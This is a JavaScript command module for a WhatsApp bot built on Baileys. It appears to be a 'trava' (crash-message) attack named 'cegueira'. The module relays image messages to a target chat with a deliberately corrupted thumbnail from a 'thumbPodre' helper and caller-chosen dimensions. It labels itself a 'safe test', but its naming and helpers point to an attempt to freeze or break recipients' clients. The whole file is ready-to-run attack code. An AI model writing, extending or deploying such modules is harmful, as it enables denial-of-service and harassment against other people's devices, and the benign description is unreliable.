import { PREFIX } from "../../../config.js";
import { executarTrava, novoId, numero, thumbPodre, THUMB, sleep } from "../../../utils/travaLib.js";

const mod = {
  slug: "cegueira",
  nome: "cegueira",
  async run(sock, jid, opts = {}) {
    const { prepareWAMessageMedia } = await import("baileys");
    const lado = Math.min(numero(opts, "lado", 128), 512);
    const rep = Math.min(numero(opts, "rep", 1), 3);

    const up = await prepareWAMessageMedia({ image: THUMB }, { upload: sock.waUploadToServer });

    for (let i = 0; i < rep; i++) {
      await sock.relayMessage(
        jid,
        {
          imageMessage: {
            ...up.imageMessage,
            mimetype: "image/jpeg",
            width: lado,
            height: lado,
            fileLength: up.imageMessage?.fileLength ?? 0,
            jpegThumbnail: thumbPodre(lado),
            caption: "🦠 cegueira " + i,
          },
        },
        { messageId: novoId() }
      );
      if (i < rep - 1) await sleep(300);
    }
  },
};

export default {
  name: "cegueira",
  description: "Teste seguro de envio serializado de imagem.",
  commands: ["cegueira", "trava-cegueira"],
  usage: `${PREFIX}trava cegueira --rep 5`,
  handle: (ctx) => executarTrava(ctx, mod),
};